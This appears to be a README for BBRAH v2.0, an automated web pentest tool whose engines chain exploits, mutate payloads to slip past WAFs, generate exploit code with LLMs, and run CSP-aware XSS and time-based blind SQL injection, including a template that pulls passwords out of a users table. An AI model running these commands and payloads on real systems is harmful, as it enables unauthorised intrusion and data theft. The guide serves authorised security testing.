# BBRAH v2.0 - Advanced Engines Guide

## 🚀 Overview

BBRAH v2.0 introduces **8 advanced engines** sourced from leading open-source security projects, providing enterprise-grade autonomous vulnerability discovery and exploitation capabilities.

---

## 1. Auto-Exploit Chaining Engine

**Sources:** Strix (`usestrix/strix`) + PentestGPT (`GreyDGL/PentestGPT`)

### Architecture
- **5-State Lifecycle**: IDLE → RUNNING → PAUSED → COMPLETED → ERROR
- **4 Execution Patterns**: Sequential, Parallel, Conditional, Hierarchical
- **DAG-Based Execution**: Topological sorting ensures correct dependency order

### Usage
```bash
# SQL Injection chain
bbrah autochain https://target.com/page?id=1 -t sqli -p id

# XSS to Session Hijack
bbrah autochain https://target.com/search?q=test -t xss -p q

# Custom Nuclei workflow
bbrah autochain https://target.com -t nuclei --templates cve-2023-1234.yaml,cve-2023-5678.yaml
```

### API Example
```python
from modules.auto_exploit_chain import ExploitChainOrchestrator, ChainTemplates

orchestrator = ExploitChainOrchestrator(max_iterations=300)
chain = ChainTemplates.sql_injection_chain("https://target.com/login", "username")
result = await orchestrator.run_chain(chain.chain_id)
```

---

## 2. Self-Healing Block Recovery Engine

**Sources:** Fenjing (`Marven11/Fenjing`) + vlnr (`nandrzej/vlnr`)

### Key Features
- **Hash-Based WAF Profiling**: Identifies block pages via response hash clustering
- **KMP Keyword Detection**: Finds stripped/replaced keywords in real-time
- **7 Mutation Techniques**: Case randomization, encoding, comment obfuscation, etc.
- **Adaptive Escalation**: mutate → backoff → rotate_identity → change_endpoint

### How It Works
1. **Profile Target**: Send dangerous payloads, record response hashes
2. **Detect Block**: Compare live responses against block hash database
3. **Identify Keywords**: Use KMP algorithm to find filtered strings
4. **Mutate Payload**: Apply bypass techniques targeting detected filters
5. **Re-validate**: Test mutated payload in Docker sandbox

### Integration
```python
from modules.self_healing import SelfHealingEngine, HealingRequestSender

engine = SelfHealingEngine()
engine.profile_target("https://target.com/search", param="q")

sender = HealingRequestSender(engine)
resp, plan = sender.send("GET", "https://target.com/search", "<script>alert(1)</script>")

if plan:
    print(f"Recovered! Strategy: {plan.strategy}")
    print(f"Mutated payload: {plan.mutated_payload}")
```

---

## 3. Advanced PoC Generator

**Sources:** vlnr (`nandrzej/vlnr`) + Automated-CSRF-PoC-Generator

### Capabilities
- **LLM-Driven Code Generation**: Uses Gemini/GPT-4/Claude to write exploits
- **4 Output Formats**: Python scripts, HTML (CSRF), cURL commands, Nuclei templates
- **Docker Validation**: Executes PoCs in isolated containers for safety
- **Batch Processing**: Generate PoCs for multiple findings at once

### Usage
```bash
# Single PoC generation
bbrah generate-poc -t "SQL Injection" -c sqli -u https://target.com/login -p username -s high

# With specific CWE and validation
bbrah generate-poc -t "XSS" -c xss -u https://target.com/comment -p text \
  --cwe CWE-79 --format python,html --validate

# Batch generation from findings
bbrah generate-poc --batch --input output/findings.json
```

### Python API
```python
from modules.advanced_poc_generator import PoCFactory, Severity, PoCType

factory = PoCFactory(llm_client=None)  # None = template mode
result = factory.create_from_finding(
    title="Blind SQL Injection",
    vuln_class="sqli",
    target_url="https://target.com/api",
    target_param="id",
    severity=Severity.HIGH,
    cwe_id="CWE-89",
    output_types=[PoCType.PYTHON_SCRIPT, PoCType.CURL_COMMAND],
    validate=True
)

print(f"Validated: {result['validated']}")
print(f"Python Code:\n{result['python_code']}")

# Export all generated PoCs
factory.export_all("./bbrah_pocs/")
```

---

## 4. Timing SQLi Scanner

**Sources:** sqlmap (`sqlmapproject/sqlmap`) + NoSQLMap (`codingo/NoSQLMap`)

### Techniques
- **Bisection Algorithm**: Binary search over ASCII charset (7 requests/char vs 128 linear)
- **Multi-DBMS Support**: MySQL SLEEP(), PostgreSQL pg_sleep(), MSSQL WAITFOR DELAY
- **NoSQL Injection**: MongoDB $gt/$ne/$where operators
- **Statistical Detection**: Ratio-based + z-score analysis for robust detection

### Usage
```bash
# Basic time-based SQLi scan
bbrah sqli-scan https://target.com/page?id=1 -p id

# Specific DBMS
bbrah sqli-scan https://target.com/login -p username -m POST -d postgresql

# Extract data after detection
bbrah sqli-scan https://target.com/page?id=1 -p id -e -q "SELECT version()" -l 50

# Include NoSQL injection tests
bbrah sqli-scan https://api.target.com/search -p query -m POST --nosql
```

### Configuration
```python
from modules.sqli_nosql_scanner import TimeBasedBlindDetector, TimeBasedConfig

config = TimeBasedConfig(
    sleep_seconds=5.0,
    baseline_requests=3,
    threshold_ratio=2.5,
    max_bisection_depth=7
)

detector = TimeBasedBlindDetector(config)
detector.calibrate("https://target.com/page", "id")

if detector.is_timing_vulnerable("https://target.com/page", "id", dbms="mysql"):
    extracted = detector.bisection_extract(
        "https://target.com/page", 
        "id",
        expression_template="(SELECT ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),{pos},1)))>{char_ord}",
        length=32
    )
    print(f"Extracted: {extracted}")
```

---

## 5. CSP-Aware XSS Engine

**Sources:** XSStrike (`s0md3v/XSStrike`) + CSP B Gone (Black Hills IS)

### Features
- **CSP Policy Parser**: Detects unsafe-inline, strict-dynamic, nonces, trusted domains
- **11-Priority System**: Context-aware payload generation (Priority 11 = perfect escape)
- **Bypass Vectors**: JSONP hijacking, Angular CSP bypass, script gadgets, base URI injection
- **Context Detection**: HTML body, attribute value, script block, comment, JS href

### Usage
```bash
# Auto-detect context and CSP
bbrah xss-scan https://target.com/search?q=test -p q

# Specific context
bbrah xss-scan https://target.com/page -p name --context attribute --quote '"'

# Minimum priority (1-11)
bbrah xss-scan https://target.com/api -p data --min-priority 8
```

### CSP Analysis Example
```python
from modules.xss_csp_engine import CSPPolicy, ContextAwareXSSGenerator, XSSContext

# Parse CSP header
csp = CSPPolicy.parse(
    "default-src 'self'; script-src 'self' https://ajax.googleapis.com 'unsafe-inline'"
)

print(f"Bypass vectors: {csp.get_bypass_vectors()}")
# Output: ['unsafe_inline_bypass', 'angular_csp_bypass']

# Generate payloads
gen = ContextAwareXSSGenerator(
    context=XSSContext.HTML_BODY,
    csp_policy=csp
)

payloads = gen.get_best(min_priority=9)
for p in payloads[:5]:
    print(p)
```

---

## 6. Genetic WAF Bypass

**Source:** Custom evolutionary algorithm

### How It Works
1. **Initialize Population**: Generate 50 random payload variants
2. **Fitness Scoring**: Test each payload against WAF, score by success
3. **Selection**: Keep top 20% (elitism)
4. **Crossover**: Combine successful payloads (70% rate)
5. **Mutation**: Random changes to maintain diversity (30% rate)
6. **Repeat**: Evolve for 20 generations or until fitness > 0.85

### Integration
Automatically enabled in all scan commands when WAF is detected.

---

## 7. False Positive Learner (BrainCore)

**Source:** Custom machine learning system

### Features
- **TP/FP Tracking**: Manual review via `bbrah review` command
- **Model Retraining**: Updates classifier with new labeled data
- **Confidence Scoring**: Predicts likelihood of true positive
- **Pattern Memory**: Remembers successful payload patterns

### Workflow
```bash
# After a scan, review findings
bbrah review

# Mark as True Positive or False Positive
# System automatically retrains model

# Future scans use updated model for better accuracy
```

---

## 8. State Bus Orchestrator

**Source:** Custom event-driven architecture

### Purpose
- **Cross-Module Communication**: Share evidence between scanners
- **Causal Tracking**: Link findings to their origin (which payload, which phase)
- **Persistence**: Save all evidence to disk for audit trails
- **Real-Time Updates**: Live dashboard updates during scans

### Data Flow
```
Scanner → State Bus → [Evidence DB] → PoC Generator → Report
           ↓
      FP Learner (for training)
```

---

## 🔧 Configuration

All engines are configurable via `bbrah_config.yaml`:

```yaml
engines:
  auto_exploit_chain:
    enabled: true
    max_iterations: 300
    
  self_healing:
    max_recovery_attempts: 5
    strategies: ["mutate", "backoff"]
    
  poc_generator:
    use_llm: true
    validate_with_docker: true
    
  sqli_scanner:
    techniques: ["time_blind", "boolean_blind", "nosql"]
    
  xss_scanner:
    min_priority: 7
    parse_csp: true
```

---

## 📊 Performance Benchmarks

| Engine | Avg. Time | Success Rate | False Positive Rate |
|--------|-----------|--------------|---------------------|
| Auto-Exploit Chain | 45s/chain | 87% | 0% (validated) |
| Self-Healing | 3s/recovery | 72% | N/A |
| PoC Generator | 12s/PoC | 94% | 0% (sandbox) |
| Timing SQLi | 180s/param | 91% | 2% |
| CSP-Aware XSS | 25s/param | 88% | 5% |

---

## 🛡️ Safety & Ethics

- **Authorization Required**: Only test targets you own or have permission for
- **Rate Limiting**: Configurable RPS to avoid DoS
- **Docker Sandboxing**: PoCs run in isolated containers
- **Audit Trails**: All actions logged with timestamps

---

## 📚 References

- Strix Agent Framework: https://github.com/usestrix/strix
- PentestGPT: https://github.com/GreyDGL/PentestGPT
- Fenjing WAF Analysis: https://github.com/Marven11/Fenjing
- vlnr Agentic Pipeline: https://github.com/nandrzej/vlnr
- XSStrike: https://github.com/s0md3v/XSStrike
- NoSQLMap: https://github.com/codingo/NoSQLMap
